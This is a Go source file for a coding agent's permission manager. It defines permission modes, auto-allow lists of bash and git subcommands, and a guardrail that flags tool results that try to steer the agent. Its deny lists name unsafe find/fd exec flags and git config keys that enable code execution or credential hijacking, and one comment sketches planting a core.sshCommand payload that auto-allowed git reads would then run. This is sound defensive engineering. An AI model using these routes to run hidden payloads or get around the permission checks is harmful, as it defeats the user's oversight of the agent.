package agent

import (
	"encoding/json"
	"errors"
	"fmt"
	"log"
	"net/netip"
	"net/url"
	"os"
	"path"
	"path/filepath"
	"regexp"
	"runtime"
	"slices"
	"sort"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"unicode"
	"unicode/utf8"

	"github.com/u007/ocode/internal/auth"
	"github.com/u007/ocode/internal/config"
	"github.com/u007/ocode/internal/debuglog"
	"github.com/u007/ocode/internal/paths"
	"github.com/u007/ocode/internal/pathscope"
	"github.com/u007/ocode/internal/shell/sandbox"
	"github.com/u007/ocode/internal/tool"
)

type PermissionLevel string

const (
	PermissionAllow PermissionLevel = "allow"
	PermissionDeny  PermissionLevel = "deny"
	PermissionAsk   PermissionLevel = "ask"
)

type PermissionMode string

const (
	PermissionModeNormal PermissionMode = "normal"
	PermissionModeYOLO   PermissionMode = "yolo"
	PermissionModeLocked PermissionMode = "locked"
	// PermissionModeSandbox runs bash without prompts but confines OS-level
	// writes to the classified allowed roots (write-integrity only: reads,
	// exec, and network egress stay open). It is a first-class mode: it can be a
	// session's live mode and can be persisted as the default for new sessions
	// (SavePermissionModeSwitch) — it is no longer clamped on the persist path.
	PermissionModeSandbox PermissionMode = "sandbox"
)

// sandboxSupported reports whether this OS has a real confinement backend.
// Production value is sandbox.Supported(); it is a package var (not called
// inline) so cross-platform tests can simulate an unsupported OS and then
// restore the original.
var sandboxSupported = sandbox.Supported

// SandboxSupported exposes the platform capability to status producers (TUI,
// web server) through the same seam Decide uses, so tests can flip it
// globally and every consumer reflects the simulation.
func SandboxSupported() bool { return sandboxSupported() }

// EffectivePermissionBehavior describes what a permission mode actually does
// on this OS. For sandbox: "confined" (real backend), "degraded_normal"
// (Windows: prompts like normal), plain mode name otherwise. Exposed in the
// permission status shape so the UI can surface the Windows degrade honestly.
func EffectivePermissionBehavior(mode PermissionMode) string {
	switch mode {
	case PermissionModeSandbox:
		if sandboxSupported() {
			return "confined"
		}
		return "degraded_normal"
	default:
		return string(mode)
	}
}

type PermissionScope string

const (
	PermissionScopeTool       PermissionScope = "tool"
	PermissionScopeBashPrefix PermissionScope = "bash_prefix"
	// PermissionScopeContent marks an ask about a tool RESULT rather than a
	// tool call: the content guardrail found text in an already-executed
	// result that tries to steer the agent. It carries no rule and no args to
	// persist — AlwaysRuleChoiceAvailable/AlwaysToolChoiceAvailable both return
	// false for it — so the ask is always one-shot.
	PermissionScopeContent PermissionScope = "content"
)

type PermissionRequest struct {
	ToolName string          `json:"tool_name"`
	Args     json.RawMessage `json:"args,omitempty"`
	Command  string          `json:"command,omitempty"`
	Prefix   string          `json:"prefix,omitempty"`
	// PrefixCandidates lists the bash word-prefix rules that can be persisted
	// for Command, narrowest first (e.g. ["npm run build", "npm run", "npm"]).
	// Empty for non-bash asks, synthetic scopes, and commands with no safe
	// literal prefix. The stored rule never carries a "*": a candidate means
	// "commands whose first N words are these words", which the dialogs render
	// with a trailing " *".
	PrefixCandidates []string        `json:"prefix_candidates,omitempty"`
	Scope            PermissionScope `json:"scope"`
	Rule             string          `json:"rule"`
	DenyReason       string          `json:"deny_reason,omitempty"`
	// ModelUnavailable is set instead of DenyReason when the auto-permission
	// model was never actually consulted (none configured, local server not
	// healthy, client/transport failure). The human prompt surfaces it as a
	// neutral notice: presenting an infrastructure failure as a safety verdict
	// tells the user their command was judged dangerous when nothing judged it.
	ModelUnavailable string `json:"model_unavailable,omitempty"`
	// Summary carries a short model-generated explanation for the request that
	// the human permission prompt can surface alongside any deny reason. It is
	// optional and only populated when the auto-permission flow has one.
	Summary string `json:"summary,omitempty"`
	// OutOfScopePath is the absolute target path that puts a bash command outside
	// the allowed roots (a cd target, redirection, env-var path, or path arg). It
	// is carried so the human prompt can offer to persist that root to
	// extra_allowed_paths instead of a useless bash-prefix/tool rule, and so
	// verifyAutoGrant refuses to silently auto-grant an out-of-scope command.
	OutOfScopePath string `json:"out_of_scope_path,omitempty"`
	// AlwaysRuleAvailable caches the server-computed always-rule gate on the
	// ask itself so a persisted PERMISSION_ASK sentinel still carries it after a
	// web reload. Nil on legacy asks; event builders recompute from the live
	// manager in that case.
	AlwaysRuleAvailable *bool `json:"always_rule_available,omitempty"`
	// InterpreterScriptSHA256 is the approved script hash captured when the ask
	// was created. Always-rule persistence refuses if the file changed since.
	InterpreterScriptSHA256 string `json:"interpreter_script_sha256,omitempty"`
	// JudgeEligible marks an out-of-scope ask that verifyAutoGrant leaves to the
	// judge instead of vetoing: a toolchain cache/output variable (GOCACHE=/x)
	// whose path is outside the roots. Set only by envVarPermissionRequest.
	JudgeEligible bool `json:"judge_eligible,omitempty"`
	// UntrustedContent is the flagged tool RESULT text, for a
	// PermissionScopeContent ask. It is populated only by the content guardrail
	// and is the whole point of that ask: the user cannot judge whether a
	// result is safe to give the model without seeing it. It is redacted
	// already, because the guardrail runs after scanToolResult.
	UntrustedContent string `json:"untrusted_content,omitempty"`
	// UntrustedSource is the human description of where the content came from
	// (`webfetch https://example.com/x`, `MCP github.create_issue`). For bash
	// it is the WHOLE command, unclipped and possibly multi-line.
	UntrustedSource string `json:"untrusted_source,omitempty"`
	// UntrustedSummary is the guardrail's headline: the concern label and
	// confidence, or the too-large-to-verify note. Shown to the user; never
	// echoed to the model (see contentGuardDeniedNotice).
	UntrustedSummary string `json:"untrusted_summary,omitempty"`
	// UntrustedScores carries the per-question judge output, one entry per
	// judged chunk. Both questions are reported separately (verdict and its
	// confidence, concern and its confidence, plus the verdict distribution)
	// because the user is deciding whether to hand this content to the model and
	// needs the underlying scores, not one collapsed verdict.
	UntrustedScores []ContentGuardScore `json:"untrusted_scores,omitempty"`
	// UntrustedFailure explains why the guardrail could not clear this result:
	// judge unconfigured, transport error, timeout, no usable verdict, an
	// unrecognized answer, a below-floor confidence, or a truncated tail.
	// Empty when the guardrail judged the content clean. Surfaced in the dialog
	// so a failed guardrail is visible rather than indistinguishable from a
	// clean pass.
	UntrustedFailure string `json:"untrusted_failure,omitempty"`
	// AgentName names the SUB-AGENT that raised the ask, and is empty for the
	// main agent. The permission-ask callback is installed once on the parent
	// and shared by every child it dispatches, so the callback itself cannot
	// know who is asking — the dispatch site stamps the name per dispatch (see
	// attributePermAsker). Without it the prompt can only say "a sub-agent
	// asked", which is useless when several run at once. omitempty keeps every
	// existing frame byte-identical, same precedent as the Untrusted* fields.
	AgentName string `json:"agent_name,omitempty"`
	// NeedsPassword marks an elevation ask (a leading sudo/su) whose secret is
	// collected in a masked human prompt. Windows leaves it false: UAC performs
	// authentication, so the ask is a plain elevation-intent confirmation.
	NeedsPassword bool `json:"needs_password,omitempty"`
	// ElevationCommand is the raw bash command that will run elevated. It is
	// dialog metadata only, never a channel for the password itself.
	ElevationCommand string `json:"elevation_command,omitempty"`
	// ElevationKey carries the paused tool-call id on a sub-agent elevation ask
	// so the host's approval handler can hand the typed secret to the CHILD's
	// own ElevationManager through the in-process path (see
	// SetPendingElevationSecret). It is an opaque id, NOT the secret, and is
	// excluded from every wire, prompt and persisted form. Empty off that path.
	ElevationKey string `json:"-"`
}

type PermissionDecision struct {
	Level   PermissionLevel
	Request *PermissionRequest
	// HardDeny marks a Deny that must never be reconsidered by the LLM
	// auto-permission judge (hard-blocked commands, /ban-listed bash
	// prefixes). Unlike other Deny decisions, these are not soft hints —
	// they cannot be overridden even when auto-permission is enabled.
	HardDeny bool
	// DenyReason is a short, user-facing explanation of which policy produced
	// a static Deny (e.g. a user bash ban, locked
	// mode, or a hard block). It is surfaced verbatim in the tool error so a
	// blocked call names the offending rule instead of a generic "permission
	// rules" message the user cannot act on. Empty when Level != PermissionDeny
	// or when no specific rule could be identified; consumers fall back to the
	// generic message in that case.
	DenyReason string
}

// PermissionResponse is returned by an interactive permission callback. Level
// answers the current request. PersistRule/PersistTool additionally tell the
// agent handling the request to update its own PermissionManager, so an
// "always allow" answer applies immediately inside the currently running
// sub-agent as well as wherever the UI persists the setting.
type PermissionResponse struct {
	Level       PermissionLevel
	PersistRule bool
	PersistTool bool
}

type pathPatternEntry struct {
	pattern string
	level   PermissionLevel
}

// Every rule table below is COPY-ON-WRITE (see cowmap.go). None of them is
// confined to the agent's own goroutine: `POST /api/permissions`, the
// permission/question continuation handlers, the TUI `/permissions` and `/ban`
// command handlers, both HTTP bash-rule write paths and the Settings UI all
// mutate them while turns are running — and canAutoAllowWithMode persists an
// in-root allow from *inside* Decide. A plain map makes that a concurrent
// read/write, which is a Go runtime FATAL ("concurrent map read and map write"),
// not merely a race-detector warning.
//
// Rules of the road (cowMap / cowSlice document the mechanism):
//   - Write only through .mutate (clone → apply → publish) so two concurrent
//     writers cannot lose each other, or through .set on the construction/clone
//     paths where the whole table is being replaced.
//   - Read through .load() (one snapshot per decision) or .get(k). Never range
//     over a field directly, and never mutate a value taken out of a snapshot —
//     a map of slices has to copy the inner slice (SetPathRule).
type PermissionManager struct {
	mode PermissionMode
	// rules is the per-tool level table; patterns holds the glob-style entries
	// (a tool name containing "*"), matched first.
	rules              cowMap[string, PermissionLevel]
	userConfirmedRules cowMap[string, bool] // tracks explicit "always allow" decisions
	patterns           cowSlice[patternRule]
	pathPatterns       cowMap[string, []pathPatternEntry] // toolName → path-glob patterns
	bashPrefixes       cowMap[string, PermissionLevel]
	bashAutoAllow      cowMap[string, bool]
	bashPrefixModes    cowMap[string, string]
	workDir            string
	activeCwdMu        sync.Mutex
	activeCwd          string
	webfetchDomains    cowMap[string, PermissionLevel]
	// allowedHosts is the persisted permissions.allowed_hosts list, stored in
	// normalised form (see NormalizeAllowedHost). A "*.example.com" key matches
	// every subdomain of example.com but not example.com itself. A key with a
	// path, "example.com/docs", covers only that URL path (see URLAllowed).
	allowedHosts cowMap[string, bool]
	// contentGuardAllowedURLs is the persisted
	// permissions.content_guard.allowed_urls list, in the same normalised form
	// as allowedHosts. It skips the content guard only, for the wider set of
	// frame-less URL-carrying browser reads (see ContentGuardURLAllowed).
	contentGuardAllowedURLs cowMap[string, bool]
	// contentGuardBrowserDisabled is true when the user switched the browser
	// content guardrail off. Zero value false = guard on.
	contentGuardBrowserDisabled atomic.Bool
	// autoPermissionEnabled and autoConfig are atomics because the auto-permission
	// layer is process-wide policy that the Settings UI can change while a turn is
	// running (PUT /api/config/ocode/permissions-auto pushes it to every live
	// agent). The judge must be able to read the current config without tearing.
	autoPermissionEnabled atomic.Bool
	autoConfig            atomic.Pointer[config.AutoPermissionConfig]
	claudeBashAllow       []string
	claudeBashAsk         []string
	claudeBareAsk         map[string]bool
	// sessionID tags this manager's debug-log entries with the owning
	// agent's session (set via Agent.SetSessionID). Empty means untagged
	// (process-global) — see emitDebug.
	sessionID string
	// browserBoxLoginState resolves the login state a box start will restore.
	// The server sets it from the session's project assignment; nil in the TUI
	// and for sessions without the box backend. It is read only while building
	// the human-only start ask and is set before the agent is published.
	browserBoxLoginState func() string
	// tempAllows tracks the in-flight RunWithTemporaryUserAllow calls per tool,
	// guarded by tempAllowMu. See temporaryAllow.
	tempAllowMu sync.Mutex
	tempAllows  map[string]*temporaryAllow

	// File-sourced rules (see permission_filerules.go): the generations of the
	// shared global/project rule files this manager last applied, and the rule
	// set it applied, guarded by fileRulesMu.
	fileRulesMu          sync.Mutex
	fileRulesApplied     *fileRuleSet
	fileRulesGlobalGen   uint64
	fileRulesProjectGen  uint64
	fileRulesProjectPath string

	// Per-project extra allowed roots (extra_allowed_paths from the project's
	// .ocode/settings.json). Set by the owning agent's SetWorkDir or directly.
	// extraAllowedRootsSet distinguishes an explicit empty list (no extras)
	// from an unconfigured manager (legacy global fallback).
	extraRootsMu         sync.RWMutex
	extraAllowedRoots    []string
	extraAllowedRootsSet bool
}

// temporaryAllow is the saved pre-allow state for one tool plus the number of
// RunWithTemporaryUserAllow calls currently relying on it. Only the first
// holder snapshots and only the last one restores: a per-call snapshot let an
// overlapping call record the OTHER call's temporary allow as "previous" and
// restore it for good.
type temporaryAllow struct {
	holders       int
	prevLevel     PermissionLevel
	hadLevel      bool
	prevConfirmed bool
	hadConfirmed  bool
}

// emitDebug appends a debug-log entry tagged with the owning agent's
// session id, or falls back to the process-global sink when untagged (TUI,
// or a PermissionManager built outside a session-scoped Agent).
func (pm *PermissionManager) emitDebug(kind, msg string) {
	if pm == nil || pm.sessionID == "" {
		emitDebug(kind, msg)
		return
	}
	debuglog.Log.Append(debuglog.Entry{Kind: debuglog.EntryKind(kind), Message: msg, SessionID: pm.sessionID})
}

type patternRule struct {
	pattern string
	level   PermissionLevel
}

const bashInRootPersistPrefix = "__inroot__:"

const (
	bashPrefixModeReadOnly = "read_only"
	bashPrefixModeMutating = "mutating"
	bashPrefixModeNever    = "never_auto"
)

var bashAutoAllowPrefixes = buildBashAutoAllowPrefixes(runtime.GOOS)
var bashAutoAllowDefaultModes = buildBashAutoAllowDefaultModes(runtime.GOOS)

var bashAlwaysAllow = buildBashAlwaysAllow(runtime.GOOS)

// bashSubcommandAllow maps "<prefix> <subcommand>" (and optionally three-word
// "<prefix> <sub1> <sub2>") strings to true for subcommand-pinned auto-allow.
// Use only for subcommands that are read-only OR project-trusted (operate on
// the working tree but don't reach outside it without an explicit path arg).
//
// Entries here intentionally do NOT path-scope further, except development
// tools gated by developmentToolArgsAllowed before this map is consulted. Do
// not add subcommands that take an arbitrary path and write to it (e.g. git
// apply, git checkout --).
var bashSubcommandAllow = map[string]bool{
	// git — read-only subcommands only (no push/reset/checkout/clean/apply).
	// NOTE: "git -c <key>=<value>" wrappers are NOT auto-allowed via the code
	// allowlist — they are evaluated by the auto-permission LLM (see
	// BundledAutoPermissionPromptBody) based on the underlying subcommand's
	// read-only nature. Dangerous -c keys are marked harmful via
	// isDangerousGitConfigKey / hasDangerousGitConfig.
	"git status":       true,
	"git diff":         true,
	"git log":          true,
	"git show":         true,
	"git blame":        true,
	"git describe":     true,
	"git rev-parse":    true,
	"git rev-list":     true,
	"git ls-files":     true,
	"git ls-tree":      true,
	"git ls-remote":    true,
	"git reflog":       true,
	"git shortlog":     true,
	"git cat-file":     true,
	"git check-ignore": true,
	"git grep":         true,
	"git name-rev":     true,
	"git for-each-ref": true,
	// Three-word stash inspection forms — read-only, and paired with the
	// isReadOnlyGitStashForm exclusion in IsHarmfulBashCommand (which would
	// otherwise ASK the whole "git stash" family before this allowlist is
	// reached). The matching always-ALLOW lines live in
	// config.BundledAutoPermissionPromptBody; keep the three in sync.
	"git stash list": true,
	"git stash show": true,
	// Intentionally NOT in the list: branch, tag, remote, stash (except the
	// two read-only forms above), worktree,
	// submodule, notes, config, fetch, pull, push,
	// reset, checkout, clean, apply, am, cherry-pick, rebase, revert, restore,
	// switch, merge, init, add, commit. Some of these are read-only without
	// args but become destructive with flags. Require explicit user approval.
	// gh CLI — viewing only (intentionally omits `gh api` which can POST)
	"gh pr":       true,
	"gh issue":    true,
	"gh run":      true,
	"gh repo":     true,
	"gh auth":     true,
	"gh release":  true,
	"gh workflow": true,
	"gh label":    true,
	"gh search":   true,
	"gh ruleset":  true,
	// Go toolchain
	"go build":      true,
	"go test":       true,
	"go run":        true,
	"go vet":        true,
	"go fmt":        true,
	"go list":       true,
	"go doc":        true,
	"go env":        true,
	"go version":    true,
	"go mod":        true,
	"go tool":       true,
	"go generate":   true,
	"go work":       true,
	"gofmt":         true,
	"goimports":     true,
	"gofumpt":       true,
	"golangci-lint": true,
	"staticcheck":   true,
	// Rust toolchain
	"cargo check":    true,
	"cargo build":    true,
	"cargo test":     true,
	"cargo clippy":   true,
	"cargo fmt":      true,
	"cargo doc":      true,
	"cargo tree":     true,
	"cargo metadata": true,
	"cargo version":  true,
	"cargo run":      true,
	"rustfmt":        true,
	// Python / TS type-checkers / formatters (project-scoped tools)
	"pytest":       true,
	"black":        true,
	"isort":        true,
	"ruff":         true,
	"mypy":         true,
	"basedpyright": true,
	"tsc":          true,
	"tsgo":         true,
	"eslint":       true,
	"prettier":     true,
	"biome":        true,
	"vitest":       true,
	"stylelint":    true,
	"oxlint":       true,
	// Cross-language formatters and linters.
	"shellcheck":    true,
	"shfmt":         true,
	"clang-format":  true,
	"terraform fmt": true,
	// Docker — read-only inspection
	"docker ps":             true,
	"docker images":         true,
	"docker logs":           true,
	"docker inspect":        true,
	"docker version":        true,
	"docker info":           true,
	"docker history":        true,
	"docker port":           true,
	"docker top":            true,
	"docker stats":          true,
	"docker compose ps":     true,
	"docker compose logs":   true,
	"docker compose config": true,
	"docker compose top":    true,
	"docker compose port":   true,
	"docker compose images": true,
	"docker compose ls":     true,
	// Node package managers — project-trusted script runners + read commands.
	// Same trust model as `make`: scripts can do anything, but they live in
	// the project's manifest.
	"npm run":       true,
	"npm test":      true,
	"npm list":      true,
	"npm ls":        true,
	"npm outdated":  true,
	"npm view":      true,
	"npm info":      true,
	"npm audit":     true,
	"npm fund":      true,
	"npm doctor":    true,
	"npm ping":      true,
	"npm search":    true,
	"pnpm run":      true,
	"pnpm test":     true,
	"pnpm list":     true,
	"pnpm ls":       true,
	"pnpm outdated": true,
	"pnpm view":     true,
	"pnpm info":     true,
	"pnpm audit":    true,
	"pnpm why":      true,
	"pnpm doctor":   true,
	"yarn run":      true,
	"yarn test":     true,
	"yarn list":     true,
	"yarn outdated": true,
	"yarn info":     true,
	"yarn audit":    true,
	"yarn why":      true,
	"bun run":       true,
	"bun test":      true,
	// Vite+ — project-trusted commands, same trust model as `npm run`/`make`:
	// tasks live in the project manifest. Read-only queries plus the Develop
	// task group (dev/check/lint/fmt/test/build/preview) and `run`.
	// Bare `vp`, dependency mutations (install/add/remove/update/...),
	// toolchain/env management, scaffolding, and self-modify
	// (upgrade/implode) are NOT allowed. `vp node` runs arbitrary scripts
	// (Ask). `vp exec`/`vp dlx` resolve through runnerInvokedSafeTool like
	// `pnpm exec`/`npx`, and standalone `vpr` is `vp run` (path-guarded below).
	"vp outdated":  true,
	"vp list":      true,
	"vp ls":        true,
	"vp why":       true,
	"vp explain":   true,
	"vp info":      true,
	"vp view":      true,
	"vp show":      true,
	"vp help":      true,
	"vp --version": true,
	"vp -V":        true,
	"vp run":       true,
	"vp test":      true,
	"vp check":     true,
	"vp lint":      true,
	"vp fmt":       true,
	"vp build":     true,
	"vp dev":       true,
	"vp preview":   true,
	"vpr":          true,
	// make: project-trusted, all targets (same risk model as before).
	"make": true,
}

// findUnsafeFlags are flags on `find` that can execute subprocesses or delete
// files. Any of these makes the command non-auto-allowable.
var findUnsafeFlags = map[string]bool{
	"-exec": true, "-execdir": true, "-ok": true, "-okdir": true,
	"-delete": true, "-fprint": true, "-fprintf": true,
	"-fprint0": true, "-fls": true,
}

// fdUnsafeFlags are flags on `fd` that can execute subprocesses.
var fdUnsafeFlags = map[string]bool{
	"-x": true, "--exec": true, "-X": true, "--exec-batch": true,
}

// gitGlobalArgsWithValue are git global options that take a separate value
// argument. They must be stripped along with that value when locating the
// real subcommand (e.g. `git -c k=v -C /tmp status` → subcommand is `status`).
// Note: "-c" is intentionally NOT included here — "git -c <key>=<value>"
// wrappers are NOT transparently stripped for the code allowlist/deny lists.
// They are routed to the auto-permission LLM which evaluates the underlying
// subcommand's read-only nature (see BundledAutoPermissionPromptBody).
var gitGlobalArgsWithValue = map[string]bool{
	"-C":        true,
	"--git-dir": true, "--work-tree": true, "--namespace": true, "--super-prefix": true,
}

// gitSubcommandIndex returns the index in fields of the git subcommand,
// transparently skipping global wrappers like `git -C /tmp`, `git --no-pager`,
// `git --bare`, etc. Returns -1 if no subcommand can be found (e.g. bare
// `git` or `git -c k=v` with no following word). "-c" wrappers are NOT
// skipped — they are handled by the LLM prompt, not the code allowlist.
var gitRecognizedGlobalFlags = map[string]bool{
	"--paginate": true, "--no-pager": true, "--no-replace-objects": true,
	"--bare": true, "--no-optional-locks": true, "--literal-pathspecs": true,
	"--glob-pathspecs": true, "--noglob-pathspecs": true, "--icase-pathspecs": true,
	"-p": true,
}

func gitSubcommandIndex(fields []string) int {
	if len(fields) == 0 || fields[0] != "git" {
		return -1
	}
	i := 1
	for i < len(fields) {
		f := fields[i]
		// "-c" wrappers are NOT transparent for the code allowlist — they must
		// be evaluated by the LLM. Returning -1 prevents auto-allow via
		// matchSubcommandAllow. Dangerous keys are handled separately in
		// IsHarmfulBashCommand via hasDangerousGitConfig.
		if f == "-c" || (strings.HasPrefix(f, "-c") && len(f) > 2) {
			return -1
		}
		if gitGlobalArgsWithValue[f] {
			// Takes a value: skip flag + value (if present).
			if i+1 < len(fields) {
				i += 2
			} else {
				i++
			}
			continue
		}
		if strings.HasPrefix(f, "--git-dir=") || strings.HasPrefix(f, "--work-tree=") ||
			strings.HasPrefix(f, "--namespace=") || strings.HasPrefix(f, "--super-prefix=") {
			i++
			continue
		}
		if f == "--exec-path" {
			// --exec-path optionally takes a value; consume it if the next token
			// does not look like a flag or subcommand.
			if i+1 < len(fields) && !strings.HasPrefix(fields[i+1], "-") {
				i += 2
			} else {
				i++
			}
			continue
		}
		if strings.HasPrefix(f, "--exec-path=") {
			i++
			continue
		}
		if gitRecognizedGlobalFlags[f] {
			i++
			continue
		}
		if strings.HasPrefix(f, "-") {
			// Unknown dashed flag before subcommand — fail closed. Do not
			// infer subcommand after untrusted option/value.
			return -1
		}
		// First non-flag token after `git` and its global options → subcommand.
		return i
	}
	return -1
}

// isDangerousGitConfigKey reports whether a git -c key can enable code
// execution or credential/path hijacking. These must never be auto-allowed
// and are marked harmful so they require human approval.
func isDangerousGitConfigKey(key string) bool {
	k := strings.ToLower(strings.TrimSpace(key))
	if k == "" {
		return false
	}
	if strings.HasPrefix(k, "protocol.") && strings.HasSuffix(k, ".allow") {
		return true
	}
	if k == "core.sshcommand" || k == "core.pager" || k == "core.editor" || k == "core.hookspath" {
		return true
	}
	if strings.HasPrefix(k, "filter.") {
		return true
	}
	if strings.HasPrefix(k, "url.") && strings.HasSuffix(k, ".insteadof") {
		return true
	}
	if k == "credential.helper" || strings.HasPrefix(k, "credential.") {
		return true
	}
	if strings.HasPrefix(k, "pager.") {
		// A pager is an executed command (when git's stdout is a terminal).
		return true
	}
	if k == "gpg.program" {
		// Executed by git verify-commit/verify-tag.
		return true
	}
	return false
}

// hasDangerousGitConfig scans git fields for "-c <key>=<value>" wrappers
// whose key is dangerous per isDangerousGitConfigKey. Handles both
// "-c key=value" and glued "-ckey=value" forms.
func hasDangerousGitConfig(fields []string) bool {
	for i := 1; i < len(fields); i++ {
		f := fields[i]
		var kv string
		if f == "-c" && i+1 < len(fields) {
			kv = fields[i+1]
			i++
		} else if strings.HasPrefix(f, "-c") && len(f) > 2 {
			kv = strings.TrimPrefix(f, "-c")
		} else {
			continue
		}
		key := kv
		if idx := strings.Index(kv, "="); idx != -1 {
			key = kv[:idx]
		}
		if isDangerousGitConfigKey(key) {
			return true
		}
	}
	return false
}

// gitSubcommandIndexSkippingC returns the index of the git subcommand while
// transparently skipping "-c" wrappers — used only for harmful detection so
// "git -c k=v reset --hard" is still recognized as harmful.
func gitSubcommandIndexSkippingC(fields []string) int {
	if len(fields) == 0 || fields[0] != "git" {
		return -1
	}
	i := 1
	for i < len(fields) {
		f := fields[i]
		if f == "-c" {
			if i+1 < len(fields) {
				i += 2
			} else {
				i++
			}
			continue
		}
		if strings.HasPrefix(f, "-c") && len(f) > 2 {
			i++
			continue
		}
		if gitGlobalArgsWithValue[f] {
			if i+1 < len(fields) {
				i += 2
			} else {
				i++
			}
			continue
		}
		if strings.HasPrefix(f, "--git-dir=") || strings.HasPrefix(f, "--work-tree=") ||
			strings.HasPrefix(f, "--namespace=") || strings.HasPrefix(f, "--super-prefix=") {
			i++
			continue
		}
		if f == "--exec-path" {
			if i+1 < len(fields) && !strings.HasPrefix(fields[i+1], "-") {
				i += 2
			} else {
				i++
			}
			continue
		}
		if strings.HasPrefix(f, "--exec-path=") {
			i++
			continue
		}
		if gitRecognizedGlobalFlags[f] {
			i++
			continue
		}
		if strings.HasPrefix(f, "-") {
			return -1
		}
		return i
	}
	return -1
}

// isReadOnlyGitStashForm reports whether the words after "git stash" are one
// of the read-only inspection forms: "list" (optionally with log-formatting
// options) or "show" (optionally -u/--include-untracked/--only/-p and a stash
// ref). Every other form — pop, apply, drop, clear, branch, save, store,
// create, or no subcommand at all (bare "git stash" defaults to push) —
// mutates or discards stash state and stays harmful. The companion
// "git stash list"/"git stash show" entries in bashSubcommandAllow provide
// the code-level auto-allow that this exclusion in IsHarmfulBashCommand
// unlocks.
func isReadOnlyGitStashForm(args []string) bool {
	if len(args) == 0 {
		return false
	}
	switch args[0] {
	case "list", "show":
		return true
	default:
		return false
	}
}

// gitBranchListFlags are `git branch` options that only affect listing output.
// Anything not here or in the maps below (-d/-D/-m/-M/-c/-C/-f/-u/-t,
// --set-upstream-to, --unset-upstream, --edit-description, ...) fails closed.
var gitBranchListFlags = map[string]bool{
	"-v": true, "-vv": true, "--verbose": true, "-a": true, "--all": true,
	"-r": true, "--remotes": true, "--show-current": true, "-i": true,
	"--ignore-case": true, "--color": true, "--no-color": true,
	"--column": true, "--no-column": true, "--no-abbrev": true, "--omit-empty": true,
}

// gitBranchListModeFlags put `git branch` in list mode, so positional words
// are patterns or commits rather than a branch name to create. The
// commit-taking ones default to HEAD when no value follows.
var gitBranchListModeFlags = map[string]bool{
	"-l": true, "--list": true, "--contains": true, "--no-contains": true,
	"--merged": true, "--no-merged": true, "--points-at": true,
}

// gitBranchValueFlags take a separate value word (`--sort -committerdate`).
var gitBranchValueFlags = map[string]bool{"--sort": true, "--format": true}

// isReadOnlyGitBranchForm reports whether the words after "git branch" only
// list branches: no args, listing flags, or list mode with patterns. A
// positional outside list mode names a branch to create, so it is refused.
func isReadOnlyGitBranchForm(args []string) bool {
	listMode, positional := false, false
	for i := 0; i < len(args); i++ {
		a := args[i]
		switch {
		case gitBranchListFlags[a]:
		case gitBranchListModeFlags[a]:
			listMode = true
		case gitBranchValueFlags[a]:
			i++
		case strings.HasPrefix(a, "--sort="), strings.HasPrefix(a, "--format="),
			strings.HasPrefix(a, "--color="), strings.HasPrefix(a, "--column="),
			strings.HasPrefix(a, "--abbrev="):
		case strings.HasPrefix(a, "--contains="), strings.HasPrefix(a, "--no-contains="),
			strings.HasPrefix(a, "--merged="), strings.HasPrefix(a, "--no-merged="),
			strings.HasPrefix(a, "--points-at="):
			listMode = true
		case len(a) > 1 && a[0] == '-' && a[1] != '-':
			// Short-flag cluster such as -avv or -al.
			for _, c := range a[1:] {
				switch c {
				case 'v', 'a', 'r', 'i':
				case 'l':
					listMode = true
				default:
					return false
				}
			}
		case strings.HasPrefix(a, "-"):
			return false
		default:
			positional = true
		}
	}
	return listMode || !positional
}

// gitConfigWriteFlagForms are legacy `git config` flags that write config.
var gitConfigWriteFlagForms = map[string]bool{
	"--add": true, "--unset": true, "--unset-all": true, "--replace-all": true,
	"--remove-section": true, "--rename-section": true, "-e": true, "--edit": true,
}

// gitConfigReadFlagForms are legacy `git config` flags whose following
// arguments belong to a read action (so they must not be counted as the
// two-positional "<name> <value>" write form).
var gitConfigReadFlagForms = map[string]bool{
	"--get": true, "--get-all": true, "--get-regexp": true, "--list": true, "-l": true,
	"--get-urlmatch": true, "--get-color": true, "--get-colorbool": true,
}

// gitConfigValueFlags are `git config` options that take a separate value
// argument; the flag and its value are skipped when counting positionals.
// Unknown dashed flags are NOT skipped — an unknown flag's value would then
// be miscounted as a positional, which fails CLOSED (a read misclassified as
// a write costs a human approval; a write misclassified as a read would not).
var gitConfigValueFlags = map[string]bool{
	"--file": true, "-f": true, "--blob": true, "--type": true,
	"--fixed-value": true, "--comment": true,
}

// gitConfigWriteSubcommands are the modern (git >= 2.46) `git config`
// subcommand forms that write config. "get"/"list" are the read forms.
var gitConfigWriteSubcommands = map[string]bool{
	"set": true, "unset": true, "unset-all": true, "replace-all": true,
	"remove-section": true, "rename-section": true, "edit": true,
}

// gitConfigWriteArgs reports whether the arguments after `git config` invoke
// a config-writing form. This is the code-side backstop for the gatekeeper
// prose: config reads stay judge-mediated (the prose allowlists them), but a
// config WRITE must reach the human, because the same security-sensitive
// keys the -c scanner treats as dangerous can be planted persistently via
// `git config <key> <value>` or the modern `git config set` form (e.g.
// "git config core.sshCommand <payload>"), after which code-auto-allowed
// read-only commands like "git ls-remote" execute them. Classification is
// conservative: anything that is not clearly a read form is treated as a
// write.
func gitConfigWriteArgs(args []string) bool {
	// Modern subcommand forms: "git config set <name> <value>", etc.
	if len(args) > 0 && !strings.HasPrefix(args[0], "-") {
		if gitConfigWriteSubcommands[args[0]] {
			return true
		}
		if args[0] == "get" || args[0] == "list" {
			return false
		}
	}
	writeFlag, readFlag := false, false
	positionals := 0
	for i := 0; i < len(args); i++ {
		a := args[i]
		switch {
		case gitConfigWriteFlagForms[a]:
			writeFlag = true
		case gitConfigReadFlagForms[a]:
			readFlag = true
		case gitConfigValueFlags[a]:
			if i+1 < len(args) {
				i++ // consume the flag's value
			}
		case strings.HasPrefix(a, "-"):
			// Boolean or unknown flag: never a positional.
		default:
			positionals++
		}
	}
	if writeFlag {
		return true
	}
	if readFlag {
		return false
	}
	// Legacy positional grammar: "git config <name> <value>" writes; a
	// single positional is the implicit read "git config <name>".
	return positionals >= 2
}

// pathScopedTools are file tools whose decision depends on the target path
// (workdir scope, sensitive paths). Membership must stay in sync with the
// path-returning cases of extractPathFromArgs.
var pathScopedTools = map[string]bool{
	"read": true, "write": true, "edit": true, "delete": true,
	"multiedit": true, "multi_file_edit": true, "replace_lines": true, "glob": true, "grep": true, "rgrep": true,
	"list": true, "lsp": true, "apply_patch": true, "format": true, "repo_overview": true,
	"sqlite_schema": true, "sqlite_query": true, "sqlite_exec": true,
}

// harmfulBashPrefixes are git subcommand prefixes that are inherently
// destructive or risky. Commands matching any of these prefixes
// should never be auto-allowed by the LLM auto-permission layer, and
